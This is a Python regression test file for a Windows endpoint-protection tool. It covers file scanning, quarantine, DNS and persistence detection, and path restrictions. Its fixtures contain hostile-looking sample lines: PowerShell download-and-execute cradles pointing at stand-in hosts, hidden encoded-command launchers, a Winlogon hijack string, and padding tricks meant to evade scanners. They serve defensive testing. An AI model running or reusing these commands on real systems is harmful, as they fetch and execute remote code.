# -*- coding: utf-8 -*-
"""免费增强单元/回归测试（临时目录，无破坏性；不触碰 live 任务与设置）。"""
import io, json, os, shutil, struct, sys, tempfile, threading, time, zipfile, xml.etree.ElementTree as ET
try:
    import winreg
except Exception:
    winreg = None

DEV = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
ROOT = tempfile.mkdtemp(prefix="sf-free-test-")
shutil.rmtree(ROOT, ignore_errors=True)
os.makedirs(ROOT)
# 测试隔离：不读写真实用户数据目录 / ProgramData 安全状态目录
os.environ["LOCALAPPDATA"] = os.path.join(ROOT, "_localappdata")
os.environ["SILVERFOX_SECURE_DIR"] = os.path.join(ROOT, "_secure")
os.makedirs(os.environ["LOCALAPPDATA"], exist_ok=True)
os.makedirs(os.environ["SILVERFOX_SECURE_DIR"], exist_ok=True)
sys.path.insert(0, os.path.join(DEV, "app"))
import fileguard, quarantine, persist, dnsmon, sysaudit, sysmon_guard, heal_system
fails = []


def check(name, cond, detail=""):
    print(("PASS " if cond else "FAIL ") + name + (" :: " + str(detail)[:180] if detail else ""))
    if not cond:
        fails.append(name)


def mk_pe(path):
    data = bytearray(512)
    data[0:2] = b"MZ"
    struct.pack_into("<I", data, 0x3C, 64)
    data[64:68] = b"PE\x00\x00"
    open(path, "wb").write(data)


def mk_motw(path, zone=3):
    try:
        with open(path + ":Zone.Identifier:$DATA", "w", encoding="ascii") as f:
            f.write("[ZoneTransfer]\nZoneId=%d\n" % zone)
        return True
    except Exception as e:
        print("ADS write unavailable:", e)
        return False


# ---------------- fileguard static precheck ----------------
print("== fileguard static ==")
d = os.path.join(ROOT, "fg"); os.makedirs(d)
p_pdf = os.path.join(d, "report.pdf"); open(p_pdf, "wb").write(b"%PDF-1.4 harmless")
r = fileguard._static_analyze(p_pdf, sig_result={"kind": "unknown"})
check("benign pdf clean/low", r["level"] in ("clean", "low"), r["level"])

p_txt = os.path.join(d, "notes.txt"); open(p_txt, "w").write("hello")
r = fileguard._static_analyze(p_txt, sig_result={"kind": "unknown"})
check("benign txt clean", r["level"] == "clean" and r["score"] == 0, (r["level"], r["score"]))

p_signed = os.path.join(d, "setup-signed.exe"); mk_pe(p_signed)
r = fileguard._static_analyze(p_signed, sig_result={"kind": "ok", "cn": "Microsoft Corporation", "signer": "CN=Microsoft Corporation"})
check("signed PE no MOTW not high", r["level"] in ("clean", "low"), (r["level"], r["score"], r["reasons"]))

p_unsigned = os.path.join(d, "invoice.pdf.exe"); mk_pe(p_unsigned); mk_motw(p_unsigned)
r = fileguard._static_analyze(p_unsigned, sig_result={"kind": "unsigned"})
check("double ext + unsigned + MOTW high/critical", r["level"] in ("high", "critical"), (r["level"], r["score"]))
check("double extension reason present", any(x["rule_id"] == "FG004" for x in r["reasons"]))
check("MOTW reason present", any(x["rule_id"] == "FG006" for x in r["reasons"]))

p_disguise = os.path.join(d, "photo.jpg"); mk_pe(p_disguise)
r = fileguard._static_analyze(p_disguise, sig_result={"kind": "unknown"})
check("PE disguised as jpg critical", r["level"] == "critical" and any(x["rule_id"] == "FG005" for x in r["reasons"]), (r["level"], r["score"]))

p_ioc = os.path.join(d, "bcCfOw.exe"); mk_pe(p_ioc)
r = fileguard._static_analyze(p_ioc, sig_result={"kind": "ok", "cn": "Microsoft Corporation", "signer": "CN=Microsoft Corporation"})
check("IOC filename critical", r["level"] == "critical" and any(x["rule_id"] == "FG003" for x in r["reasons"]), r["level"])

p_lnk = os.path.join(d, "发票.pdf.lnk")
open(p_lnk, "wb").write(("powershell.exe -enc SQBFAFgA C:\\Users\\Public\\payload.ps1").encode("utf-16le"))
r = fileguard._static_analyze(p_lnk, sig_result={"kind": "unknown"})
check("LNK with powershell -enc writable target high+", r["level"] in ("high", "critical") and any(x["rule_id"] in ("FG013", "FG014") for x in r["reasons"]), (r["level"], r["score"], [x["rule_id"] for x in r["reasons"]]))

p_ps1 = os.path.join(d, "update.ps1")
open(p_ps1, "w", encoding="utf-8").write("powershell -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA; IEX (New-Object Net.WebClient).DownloadString('http://1.2.3.4/a')")
r = fileguard._static_analyze(p_ps1, sig_result={"kind": "unknown"})
check("suspicious script high+", r["level"] in ("high", "critical") and any(x["rule_id"] in ("FG016", "FG017") for x in r["reasons"]), (r["level"], r["score"], len(r["reasons"])))

p_zip_ok = os.path.join(d, "docs.zip")
with zipfile.ZipFile(p_zip_ok, "w") as z:
    z.writestr("readme.txt", "hello")
r = fileguard._static_analyze(p_zip_ok, sig_result={"kind": "unknown"})
check("benign zip low/clean", r["level"] in ("clean", "low"), (r["level"], r["score"]))

p_zip_bad = os.path.join(d, "资料.zip")
with zipfile.ZipFile(p_zip_bad, "w") as z:
    z.writestr("发票.pdf.lnk", "x")
    z.writestr("setup.exe", b"MZ")
r = fileguard._static_analyze(p_zip_bad, sig_result={"kind": "unknown"})
check("zip with lnk/exe medium+", r["level"] in ("medium", "high", "critical") and any(x["rule_id"] == "FG019" for x in r["reasons"]), (r["level"], r["score"]))

# FileGuard baseline + new file queue
fg_root = os.path.join(ROOT, "watch"); os.makedirs(fg_root)
mk_pe(os.path.join(fg_root, "old_setup.exe"))
got = []
fg = fileguard.FileGuard(on_finding=lambda res: got.append(res), run_defender=False, scan_roots=[fg_root])
fg.scan_now(baseline=True)
check("FileGuard baseline does not alert old file", not got and fg.ready)
newp = os.path.join(fg_root, "new_bad.ps1")
open(newp, "w", encoding="utf-8").write("IEX (New-Object Net.WebClient).DownloadString('http://x/a') -enc AAAA -WindowStyle Hidden")
q1 = fg.scan_now(False)
time.sleep(0.7)
q2 = fg.scan_now(False)
check("FileGuard queues new file after stabilize", os.path.normcase(newp) in q2, (q1, q2))
for p in q2:
    fg._process_path(p)
check("FileGuard callback fires for high finding", any(os.path.normcase(x["path"]) == os.path.normcase(newp) and x["level"] in ("high", "critical") for x in got), [(x["name"], x["level"], x["score"]) for x in got])

# ---------------- quarantine roundtrip ----------------
print("== quarantine ==")
qroot = os.path.join(ROOT, "q"); qidx = os.path.join(qroot, "index.json")
old_root, old_idx = quarantine.ROOT, quarantine.INDEX
old_lock = quarantine._lockdown
quarantine.ROOT, quarantine.INDEX = qroot, qidx
quarantine._lockdown = lambda path: None   # 测试进程为普通权限，跳过 ACL 限制以验证索引读写
try:
    src = os.path.join(ROOT, "mal.exe"); open(src, "wb").write(b"test-payload-123")
    h = quarantine._sha256_file(src)
    res = quarantine.quarantine_file(src, "unit test", "test")
    check("quarantine move ok", res.get("ok") and not os.path.exists(src), res.get("msg"))
    lst = quarantine.list_items()
    check("quarantine list/hash", len(lst) == 1 and lst[0]["sha256"] == h and lst[0]["exists"])
    eid = lst[0]["id"]
    r2 = quarantine.restore(eid)
    check("quarantine restore ok", r2.get("ok") and os.path.isfile(src) and open(src, "rb").read() == b"test-payload-123", r2.get("msg"))
    res3 = quarantine.quarantine_file(src, "unit test 2", "test")
    eid3 = res3["entry"]["id"]
    r3 = quarantine.delete(eid3)
    check("quarantine delete ok", r3.get("ok") and not any(x["id"] == eid3 for x in quarantine.list_items()))
    check("quarantine rejects missing", not quarantine.quarantine_file(os.path.join(ROOT, "nope.exe")).get("ok"))
    wini = os.path.join(os.environ.get("WINDIR") or r"C:\Windows", "win.ini")
    if os.path.isfile(wini):
        rw = quarantine.quarantine_file(wini, "R03 test", "test")
        check("quarantine rejects system path (R03)", not rw.get("ok") and os.path.isfile(wini), rw.get("msg"))
    badext = os.path.join(ROOT, "note.bin"); open(badext, "wb").write(b"x")
    rb = quarantine.quarantine_file(badext, "ext test", "test")
    check("quarantine rejects non-risky ext", not rb.get("ok"), rb.get("msg"))
finally:
    quarantine.ROOT, quarantine.INDEX = old_root, old_idx
    quarantine._lockdown = old_lock

# ---------------- dnsmon ----------------
print("== dnsmon ==")
sample = """Windows IP 配置

    记录名称 . . . . . . . . : update.tj5dde.com
    记录类型 . . . . . . . . : 1
    生存时间 . . . . . . . . : 30
    数据长度 . . . . . . . . : 4
    部分回答 . . . . . . . . : 1.2.3.4

    记录名称 . . . . . . . . : benign.example.com
    记录类型 . . . . . . . . : 1
    数据长度 . . . . . . . . : 4
    1.2.3.5
"""
mapping, domains = dnsmon.parse_displaydns(sample)
check("parse ip->domain", mapping.get("1.2.3.4") == ["update.tj5dde.com"] and "benign.example.com" in domains, (mapping, domains))
class FakeR:
    stdout = sample.encode("mbcs", "replace")
orig_run = dnsmon.subprocess.run
dnsmon.subprocess.run = lambda *a, **k: FakeR()
try:
    dm = dnsmon.DnsMonitor()
    fs = dm.poll()
    check("dnsmon matches IOC domain", any(f["rule_id"] == "DNS001" and f["domain"] == "update.tj5dde.com" for f in fs), fs)
    check("dnsmon lookup enrich", dm.lookup("1.2.3.4") == ["update.tj5dde.com"])
finally:
    dnsmon.subprocess.run = orig_run

# ---------------- persist diff ----------------
print("== persist diff ==")
def empty_snap():
    return {"run": {}, "winlogon": {"Shell": "explorer.exe", "Userinit": r"C:\Windows\system32\userinit.exe,"},
            "appinit": {"AppInit_DLLs": "", "LoadAppInit_DLLs": 0}, "ifeo": {}, "com": {},
            "startup": [], "browser_ext": {}, "wmi": {"filters": [], "cmdline": [], "script": [], "bindings": []}, "bits": []}
base = empty_snap()
check("empty baseline no findings", persist.diff_snapshots(None, base) == [], persist.diff_snapshots(None, base))
cur1 = json.loads(json.dumps(base)); cur1["run"]["HKCU\\Run\\evil"] = "powershell -WindowStyle Hidden -enc AAAA"
f1 = persist.diff_snapshots(base, cur1)
check("new suspicious Run high", len(f1) == 1 and f1[0]["rule_id"] == "PS001" and f1[0]["level"] == "high", f1)
cur2 = json.loads(json.dumps(base)); cur2["run"]["HKCU\\Run\\OneDrive"] = r"C:\Program Files\OneDrive\OneDrive.exe /background"
f2 = persist.diff_snapshots(base, cur2)
check("new normal Run medium", len(f2) == 1 and f2[0]["rule_id"] == "PS001" and f2[0]["level"] == "medium", f2)
cur3 = json.loads(json.dumps(base)); cur3["winlogon"]["Shell"] = "explorer.exe, cmd.exe /c evil"
f3 = persist.diff_snapshots(base, cur3)
check("Winlogon change critical", any(x["rule_id"] == "PS002" and x["level"] == "critical" for x in f3), f3)
cur4 = json.loads(json.dumps(base)); cur4["wmi"]["cmdline"] = [{"name": "ev", "cmd": "powershell -enc AAA", "executable": ""}]
f4 = persist.diff_snapshots(base, cur4)
check("WMI command consumer critical", any(x["rule_id"] == "PS008" and x["level"] == "critical" for x in f4), f4)
cur5 = json.loads(json.dumps(base)); cur5["browser_ext"]["Chrome:abc"] = {"browser": "Chrome", "id": "abc", "version": "1", "name": "Evil", "permissions": ["nativeMessaging"], "dangerous": ["nativeMessaging"]}
f5 = persist.diff_snapshots(base, cur5)
check("browser dangerous extension high", any(x["rule_id"] == "PS007" and x["level"] == "high" for x in f5), f5)
_pcom = os.path.join(ROOT, "com_writable_probe.dll"); open(_pcom, "wb").write(b"MZ" + b"\0" * 62)
cur6 = json.loads(json.dumps(base)); cur6["com"]["{GUID}|InprocServer32"] = {"exe": _pcom, "raw": _pcom, "path": _pcom, "hklm_exists": False}
f6 = persist.diff_snapshots(base, cur6)
check("COM hijack in writable path high", any(x["rule_id"] == "PS005" and x["level"] == "high" for x in f6), f6)
# PersistScanner with mocked collector
pfile = os.path.join(ROOT, "persist_baseline.json")
seq = [base, cur1]
ps = persist.PersistScanner(baseline_file=pfile, collector=lambda: seq.pop(0))
first = ps.poll(); second = ps.poll(); third = ps.poll()
check("PersistScanner baseline then diff once", first == [] and len(second) == 1 and second[0]["rule_id"] == "PS001" and third == [], (first, second, third))

# live read-only persist collection (no alert assert beyond sanity)
try:
    live_snap = persist.collect_snapshot()
    check("collect_snapshot live returns structure", isinstance(live_snap.get("run"), dict) and isinstance(live_snap.get("com"), dict) and isinstance(live_snap.get("wmi"), dict))
    print("   live counts: run=%d startup=%d com=%d ext=%d ifeo=%d wmi_filters=%d bits=%d" % (
        len(live_snap.get("run") or {}), len(live_snap.get("startup") or []), len(live_snap.get("com") or {}),
        len(live_snap.get("browser_ext") or {}), len(live_snap.get("ifeo") or {}),
        len((live_snap.get("wmi") or {}).get("filters") or []), len(live_snap.get("bits") or [])))
    bf = persist.diff_snapshots(None, live_snap)
    print("   live baseline findings:", [(x["rule_id"], x["level"], x["title"]) for x in bf])
except Exception as e:
    check("collect_snapshot live", False, repr(e))

# ---------------- sysaudit read-only ----------------
print("== sysaudit ==")
fake_dg = {"admin": True, "ok": True, "realtime": True, "behavior": True, "ioav": True, "tamper": True,
           "service": True, "antivirus": True, "asr_count": 12, "asr_total": 12, "asr_missing": [], "exclusions": 0, "checked_at": 1}
au = sysaudit.audit(fake_dg)
ids = {x["id"] for x in au["items"]}
check("sysaudit items present", {"defender", "smartscreen", "firewall", "rdp", "smb445", "uac", "office_macro", "wsh", "hvci", "secureboot", "update"}.issubset(ids), sorted(ids))
print("   audit counts:", au["counts"], "fixable:", au.get("fixable"))
check("sysaudit defender risk detected", sysaudit.audit(dict(fake_dg, ok=False, realtime=False))["counts"]["risk"] >= 1)

# ---------------- sysmon parsing ----------------
print("== sysmon ==")
xml = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>25</EventID><EventRecordID>100</EventRecordID><TimeCreated SystemTime="2026-12-19T01:00:00Z"/></System><EventData><Data Name="Image">C:\\Users\\Public\\a.exe</Data><Data Name="Type">Image is replaced</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>22</EventID><EventRecordID>101</EventRecordID><TimeCreated SystemTime="2026-12-19T01:00:01Z"/></System><EventData><Data Name="QueryName">update.tj5dde.com</Data><Data Name="Image">C:\\Users\\Public\\a.exe</Data><Data Name="ProcessId">123</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>6</EventID><EventRecordID>102</EventRecordID></System><EventData><Data Name="ImageLoaded">C:\\Temp\\evil.sys</Data><Data Name="SignatureStatus">Unavailable</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/win/2004/08/events/event"><System><EventID>8</EventID><EventRecordID>103</EventRecordID></System><EventData><Data Name="SourceImage">C:\\Users\\Public\\a.exe</Data><Data Name="TargetImage">C:\\Program Files\\app\\b.exe</Data><Data Name="StartAddress">0x1000</Data></EventData></Event>
"""
evs = sysmon_guard.parse_events_xml(xml)
check("sysmon parse events", len(evs) == 4 and evs[0]["id"] == 25 and evs[1]["id"] == 22, [(e["id"], e["record_id"]) for e in evs])
ff = []
for e in evs:
    ff += sysmon_guard._event_to_finding(e)
check("sysmon tampering critical", any(f["rule_id"] == "SM025" and f["level"] == "critical" for f in ff), ff)
check("sysmon DNS IOC high", any(f["rule_id"] == "SM022" and f["level"] == "high" for f in ff), ff)
check("sysmon invalid driver high", any(f["rule_id"] == "SM006" and f["level"] == "high" for f in ff), ff)
check("sysmon remote thread medium", any(f["rule_id"] == "SM008" and f["level"] == "medium" for f in ff), ff)
try:
    ET.fromstring(sysmon_guard.CONFIG_XML)
    check("sysmon config XML valid", True)
except Exception as e:
    check("sysmon config XML valid", False, e)

# ---------------- heal_system XML ----------------
print("== heal_system xml ==")
x = heal_system.build_system_task_xml(r"C:\Users\x\Python\pythonw.exe", r"C:\ProgramData\SilverFoxSentinel\recovery\app\heal_system.py", r"C:\ProgramData\SilverFoxSentinel\recovery")
check("system task XML has SYSTEM principal", "S-1-5-18" in x and "HighestAvailable" in x and "PT1M" in x and "BootTrigger" in x and "-E -s -X utf8" in x)
try:
    ET.fromstring(x.encode("utf-16"))
    check("system task XML well-formed", True)
except Exception as e:
    check("system task XML well-formed", False, e)

# ---------------- R01/R10 安全回归 ----------------
print("== R01/R10 ==")
import paths
os.environ["PYTHONPATH"] = r"C:\Users\Public\evil"
e = paths.safe_python_env()
check("safe_python_env removes PYTHONPATH", "PYTHONPATH" not in e and e.get("PYTHONNOUSERSITE") == "1")
check("system_exe absolute", os.path.isabs(paths.system_exe("icacls.exe")) and "system32" in paths.system_exe("icacls.exe").lower())
ok_scan = os.path.join(ROOT, "scan_ok.exe"); open(ok_scan, "wb").write(b"MZ")
check("analysis allows user/temp file", fileguard.path_allowed_for_analysis(ok_scan))
wini = os.path.join(os.environ.get("WINDIR") or r"C:\Windows", "win.ini")
if os.path.isfile(wini):
    check("analysis rejects system file", not fileguard.path_allowed_for_analysis(wini))
check("system task XML has -E -s", "-E -s -X utf8" in x)

# ---------------- R15-R22 安全回归 ----------------
print("== R15-R22 ==")
import settings, devtrust, whitelist, watch, auditlog, guard, winapi
check("state dir under secure dir", paths.SECURE_STATE_DIR.lower().startswith(os.environ["SILVERFOX_SECURE_DIR"].lower()), paths.SECURE_STATE_DIR)
check("devtrust file in state dir", devtrust.FILE.lower().startswith(paths.SECURE_STATE_DIR.lower()), devtrust.FILE)
check("settings file in state dir", settings.FILE.lower().startswith(paths.SECURE_STATE_DIR.lower()), settings.FILE)
check("whitelist file in state dir", whitelist.WHITELIST_FILE.lower().startswith(paths.SECURE_STATE_DIR.lower()), whitelist.WHITELIST_FILE)
check("watch files in state dir", watch.WATCH_FILE.lower().startswith(paths.SECURE_STATE_DIR.lower()) and watch.BASELINE_FILE.lower().startswith(paths.SECURE_STATE_DIR.lower()))
check("audit log in state dir", auditlog.LOG_FILE.lower().startswith(paths.SECURE_STATE_DIR.lower()), auditlog.LOG_FILE)
check("persist baseline default in state dir", persist.PersistScanner(collector=lambda: {}).baseline_file.lower().startswith(paths.SECURE_STATE_DIR.lower()))
check("guard config in state dir", guard.CONFIG_FILE.lower().startswith(paths.SECURE_STATE_DIR.lower()))
# devtrust 直接写文件也要过滤不合格条目
os.makedirs(os.path.dirname(devtrust.FILE), exist_ok=True)
open(devtrust.FILE, "w", encoding="utf-8").write(json.dumps({"version": 1, "entries": [
    {"id": "bad", "match": {"type": "exe_prefix", "value": "C:\\"}, "expires_at": time.time() + 3600},
    {"id": "bad2", "match": {"type": "proc_name", "value": "a"}, "expires_at": time.time() + 3600},
    {"id": "expired", "match": {"type": "exe_prefix", "value": "D:\\Tools\\Old"}, "expires_at": time.time() - 10},
    {"id": "ok", "match": {"type": "exe_prefix", "value": "D:\\Tools\\App"}, "expires_at": time.time() + 3600}]}))
check("devtrust filters invalid/expired entries on load", [e.get("id") for e in devtrust.load().get("entries", [])] == ["ok"])
_de = devtrust.add("exe_prefix", r"D:\Tools\Dev", "unit")
check("devtrust add sets 24h expiry", float(_de.get("expires_at") or 0) > time.time() + 3600)
check("devtrust match works for added entry", bool(devtrust.match_any({"exe": r"D:\Tools\Dev\a.exe"})))
try: os.remove(devtrust.FILE)
except Exception: pass
# guard 备份/恢复路径限制
check("guard rejects system backup source", not guard.start_backup(r"C:\Windows\System32\config", os.path.join(ROOT, "gv")).get("ok"))
gv = os.path.join(ROOT, "gvault"); snaps = os.path.join(gv, "snapshots", "s1"); os.makedirs(snaps, exist_ok=True)
open(os.path.join(snaps, "a.txt"), "w", encoding="utf-8").write("x")
open(os.path.join(gv, "guard_manifest.json"), "w", encoding="utf-8").write(json.dumps({"version": 1, "snapshots": [{"id": "s1", "time": time.time(), "source": "D:\\x"}]}))
pd = os.environ.get("ProgramData") or r"C:\ProgramData"
check("guard rejects system restore dest", not guard.start_restore(gv, "s1", os.path.join(pd, "SilverFoxSentinel", "zz_probe")).get("ok"))
check("guard rejects snapshot id traversal", not guard.start_restore(gv, "..\\..\\x", os.path.join(ROOT, "rd")).get("ok"))
check("guard rejects vault in system dir", not guard.start_restore(os.path.join(pd, "SilverFoxSentinel"), "s1", os.path.join(ROOT, "rd2")).get("ok"))
r_ok = guard.start_restore(gv, "s1", os.path.join(ROOT, "restore_ok"))
check("guard allows user-space restore", bool(r_ok.get("ok")), r_ok.get("msg"))
time.sleep(1.2)
check("guard restore wrote file in user space", os.path.isfile(os.path.join(ROOT, "restore_ok", "a.txt")))
# watch 路径限制
check("watch rejects Windows dir", not watch.add(r"C:\Windows\System32\config")[0])
check("watch rejects ProgramData", not watch.add(pd)[0])
check("watch rejects drive root", not watch.add("C:\\")[0])
wp = os.path.join(ROOT, "watchme"); os.makedirs(wp, exist_ok=True); open(os.path.join(wp, "f.txt"), "w").write("1")
ok_w, msg_w, t_w = watch.add(wp)
check("watch allows user dir", ok_w, msg_w)
if ok_w:
    watch.remove(t_w.get("id"))
# kill 目标校验
check("kill_allowed rejects self pid", not winapi.kill_allowed(os.getpid())[0])
check("kill_allowed rejects missing pid", not winapi.kill_allowed(999999)[0])

# ---------------- R33-R35 安全回归 ----------------
print("== R33-R35 ==")
import selfdefense
check("selfdefense pending in state dir", selfdefense.PENDING_FILE.lower().startswith(paths.SECURE_STATE_DIR.lower()), selfdefense.PENDING_FILE)
check("selfdefense done/events/claims in state dir",
      selfdefense.DONE_FILE.lower().startswith(paths.SECURE_STATE_DIR.lower())
      and selfdefense.EVENTS_DIR.lower().startswith(paths.SECURE_STATE_DIR.lower())
      and selfdefense.CLAIMS_DIR.lower().startswith(paths.SECURE_STATE_DIR.lower()))
# R34 本地路径限制
check("local_path_only rejects UNC", not winapi.local_path_only(r"\\127.0.0.1\c$\Windows\win.ini")[0])
check("local_path_only rejects relative", not winapi.local_path_only(r"..\Windows\win.ini")[0])
check("local_path_only allows local fixed path", winapi.local_path_only(os.path.join(ROOT, "x.txt"))[0])
# R35 脚本 1MB 前缀填充绕过
pad = os.path.join(ROOT, "padded_evil.ps1")
with open(pad, "w", encoding="utf-8") as f:
    f.write("#" * (1024 * 1024 + 50) + "\nInvoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\n")
rp = fileguard._static_analyze(pad, sig_result={"kind": "unsigned"})
check("fileguard scans tail beyond 1MB padding", rp["level"] == "critical" and any(x["rule_id"] == "FG016" for x in rp["reasons"]),
      (rp["level"], rp["score"], [x["rule_id"] for x in rp["reasons"]]))
big = os.path.join(ROOT, "big_evil.ps1")
with open(big, "w", encoding="utf-8") as f:
    f.write("#" * (17 * 1024 * 1024) + "\nInvoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.example/a.ps1')\n")
rb = fileguard._static_analyze(big, sig_result={"kind": "unsigned"})
check("fileguard scans tail of >16MB padded script", any(x["rule_id"] == "FG016" for x in rb["reasons"]),
      (rb["level"], [x["rule_id"] for x in rb["reasons"]]))
os.remove(big)
# R36-R38 目录联接（junction）绕过
import subprocess as _sp
j = os.path.join(ROOT, "jlink_to_config")
_r = _sp.run([os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "cmd.exe"), "/c", "mklink", "/J", j, r"C:\Windows\System32\config"],
             capture_output=True, timeout=20)
if _r.returncode == 0 and os.path.lexists(j):
    try:
        check("R36 quarantine rejects junction path", not quarantine._validate_quarantine_target(os.path.join(j, "x.exe"))[0])
        check("R37 guard rejects junction source", not guard._user_space(j) and not guard.start_backup(j, os.path.join(ROOT, "jv")).get("ok"))
        check("R38 fileguard rejects junction analyze path", not fileguard.path_allowed_for_analysis(os.path.join(j, "systemprofile", "x.bin")))
        check("watch rejects junction target", not watch.validate_target_path(j)[0])
    finally:
        try: os.rmdir(j)
        except Exception: pass
else:
    print("SKIP junction tests (mklink /J unavailable)")
# R47 history 库在安全状态目录
import history
_hist_expect = True if history.DB.lower().startswith(paths.SECURE_STATE_DIR.lower()) else False
check("history db in state dir", _hist_expect, history.DB)
# R48 powershell -e/-ec 缩写与 scriptblock 检测
for nm, txt, want in [
    ("short_e.bat", "powershell.exe -e SQBFAFgA\r\n", "encoded_short"),
    ("short_ec.ps1", "powershell -ec SQBFAFgA\n", "encoded_short"),
    ("sblock.ps1", "& ([scriptblock]::Create($c))\n", "scriptblock"),
]:
    fp = os.path.join(ROOT, nm); open(fp, "w", encoding="utf-8").write(txt)
    rr = fileguard._static_analyze(fp, sig_result={"kind": "unsigned"})
    keys = [m[0] for m in (rr.get("script_matches") or [])]
    check("script pattern %s -> %s" % (nm, want), want in keys and rr["level"] in ("high", "critical"), (rr["level"], keys))
# R46 重型接口节流闸门
import server
check("heavy gate first call allowed", server._heavy_gate("_selftest_gate", 5.0)[0])
check("heavy gate immediate second call blocked", not server._heavy_gate("_selftest_gate", 5.0)[0])
# R49-R52
check("report dir in state dir", server.REPORT_DIR.lower().startswith(paths.SECURE_STATE_DIR.lower()), server.REPORT_DIR)
check("defender rejects UNC path", not server.defender_scan(r"\\127.0.0.1\c$\Windows\win.ini").get("ok"))
import stopdjvu
check("stopdjvu rejects system folder", not stopdjvu.start_job(r"C:\Windows\System32\config", os.path.join(ROOT, "sdo")).get("ok"))
uf = os.path.join(ROOT, "sd_user"); os.makedirs(uf, exist_ok=True)
_sd_ok = bool(stopdjvu.start_job(uf, os.path.join(ROOT, "sdo2")).get("ok"))
check("stopdjvu allows user folder", _sd_ok)
check("guard backup rejects UNC before touching fs", not guard.start_backup(r"\\127.0.0.1\c$\Windows", os.path.join(ROOT, "gv_unc")).get("ok"))
# R68 宏文档检测
import zipfile as _zf
docm = os.path.join(ROOT, "invoice.docm")
with _zf.ZipFile(docm, "w") as _z:
    _z.writestr("word/document.xml", "<w:document/>")
    _z.writestr("word/vbaProject.bin", b"VBA-PAYLOAD")
_rm = fileguard._static_analyze(docm, sig_result={"kind": "unsigned"})
check("macro docm with vbaProject high", _rm["level"] == "high" and any(x["rule_id"] == "FG022" for x in _rm["reasons"]),
      (_rm["level"], _rm["score"], [x["rule_id"] for x in _rm["reasons"]]))
xlsm2 = os.path.join(ROOT, "salary.xlsm"); open(xlsm2, "wb").write(b"PK\x03\x04notzip")
_rm2 = fileguard._static_analyze(xlsm2, sig_result={"kind": "unknown"})
check("macro xlsm non-zip at least medium", _rm2["level"] in ("medium", "high") and any(x["rule_id"] in ("FG021", "FG023") for x in _rm2["reasons"]),
      (_rm2["level"], [x["rule_id"] for x in _rm2["reasons"]]))
# R69 计划任务 diff
_task_cur = {"tasks": {"\\SfBad": {"name": "SfBad", "action": "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA"}}}
_tf = persist.diff_snapshots({"tasks": {}}, _task_cur)
check("new risky scheduled task -> PS010 high", any(f["rule_id"] == "PS010" and f["level"] == "high" for f in _tf), [(f.get("rule_id"), f.get("level")) for f in _tf])
_tf2 = persist.diff_snapshots(_task_cur, _task_cur)
check("unchanged scheduled task no finding", not any(f["rule_id"] == "PS010" for f in _tf2))
_tf3 = persist.diff_snapshots({"run": {}}, _task_cur)
check("legacy baseline without tasks key migrates silently", not any(f["rule_id"] == "PS010" for f in _tf3))
# R72 report 保留最近 50 份
os.makedirs(server.REPORT_DIR, exist_ok=True)
for _i in range(60):
    _rp = os.path.join(server.REPORT_DIR, f"r72-{_i}.tmp"); open(_rp, "w").write("x")
    os.utime(_rp, (time.time() - (60 - _i), time.time() - (60 - _i)))
server._prune_reports(50)
check("prune_reports keeps at most 50", len([x for x in os.listdir(server.REPORT_DIR) if x.startswith("r72-")]) <= 50)
# R101-R102 透明披露 / 任务修改 / 服务驱动 diff
_disc = server._disclosure_info()
check("disclosure lists user-visible boundaries", isinstance(_disc.get("boundaries"), list) and len(_disc["boundaries"]) >= 4 and "warnings" in _disc)
check("disclosure hides token truthfully", _disc.get("current", {}).get("kernel_driver") is False and _disc.get("current", {}).get("token_readable") is True)
import collector
check("collector resolves protected/noimage display name via tasklist", "python" in collector._resolve_protected_name(os.getpid(), 0).lower())
_tcur = {"tasks": {"\\T1": {"name": "T1", "action": "powershell.exe -enc AAA"}}, "services": {"SvcNew": {"image": r"C:\Windows\System32\svchost.exe", "type": 32}}}
_tprev = {"tasks": {"\\T1": {"name": "T1", "action": "cmd.exe /c ok"}}, "services": {}}
_fd = persist.diff_snapshots(_tprev, _tcur)
check("modified task -> PS011 high", any(f["rule_id"] == "PS011" and f["level"] == "high" for f in _fd), [(f.get("rule_id"), f.get("level")) for f in _fd])
check("new service -> PS012 medium", any(f["rule_id"] == "PS012" and f["level"] == "medium" for f in _fd), [(f.get("rule_id"), f.get("level")) for f in _fd])
_drv = persist.diff_snapshots({"services": {}}, {"services": {"DrvX": {"image": r"C:\Temp\evil.sys", "type": 1}}})
check("new kernel driver -> PS012 high", any(f["rule_id"] == "PS012" and f["level"] == "high" for f in _drv), [(f.get("rule_id"), f.get("level")) for f in _drv])
_mods = persist.diff_snapshots({"services": {"SvcX": {"image": r"C:\a.exe", "type": 16}}}, {"services": {"SvcX": {"image": r"C:\Temp\b.exe", "type": 16}}})
check("service image changed -> PS013 high", any(f["rule_id"] == "PS013" and f["level"] == "high" for f in _mods), [(f.get("rule_id"), f.get("level")) for f in _mods])
check("legacy baseline without services key migrates silently", not any(f["rule_id"] in ("PS012", "PS013") for f in persist.diff_snapshots({"run": {}}, _tcur)))
# R96 进程 DACL 加固：medium 无法结束加固后的进程
import psutil as _ps
_ch = _sp.Popen([os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "cmd.exe"), "/c", "ping -n 2 127.0.0.1 >nul"],
                creationflags=0x08000000)
time.sleep(0.3)
_okh = winapi.harden_process_acl(_ch.pid)
_denied = False
if _okh:
    try:
        _ps.Process(_ch.pid).kill()
    except Exception as _e:
        _denied = type(_e).__name__ == "AccessDenied"
check("harden_process_acl blocks medium kill", _okh and _denied, (_okh, _denied))
try: _ch.wait(timeout=8)
except Exception: pass
# v19.26 进程守护开关
import settings as _st
_st.update({"guard": True, "lite": True})
check("guard default/independent of lite", _st.get().get("guard") is True and _st.effective(_st.get()).get("guard") is True)
_st.update({"guard": False})
check("guard false persists", _st.get().get("guard") is False)
_st.update({"guard": True})
check("guard true restored", _st.get().get("guard") is True)
check("immediate stop helpers present", hasattr(server, "_fast_stop") and hasattr(server, "_kill_guard_helpers"))

